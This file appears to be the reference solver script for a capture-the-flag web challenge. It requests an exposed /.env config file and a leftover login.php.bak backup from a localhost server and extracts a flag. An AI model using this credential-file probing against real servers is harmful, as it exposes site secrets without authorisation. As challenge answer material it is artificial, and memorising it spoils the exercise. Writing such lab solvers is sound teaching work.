#!/usr/bin/env python3
"""Reference solver for the Leaky Warehouse challenge.

Usage: python solve.py [base_url]
"""
import re
import sys

import requests

FLAG_RE = re.compile(r"flag\{[^}]+\}")


def solve(base_url="http://localhost:4648"):
    base_url = base_url.rstrip("/")

    # The static server was told to hand out dotfiles too, so the config
    # file nobody deleted after the migration is just sitting there.
    print(f"[*] Fetching {base_url}/.env ...")
    resp = requests.get(f"{base_url}/.env", timeout=10)
    resp.raise_for_status()
    print(resp.text)

    match = FLAG_RE.search(resp.text)
    if not match:
        print("[-] No flag in .env, trying the old PHP backup...")
        resp = requests.get(f"{base_url}/login.php.bak", timeout=10)
        resp.raise_for_status()
        match = FLAG_RE.search(resp.text)

    if not match:
        print("[-] Flag not found.")
        sys.exit(1)

    print(f"[+] Flag: {match.group(0)}")
    return match.group(0)


if __name__ == "__main__":
    url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:4648"
    solve(url)
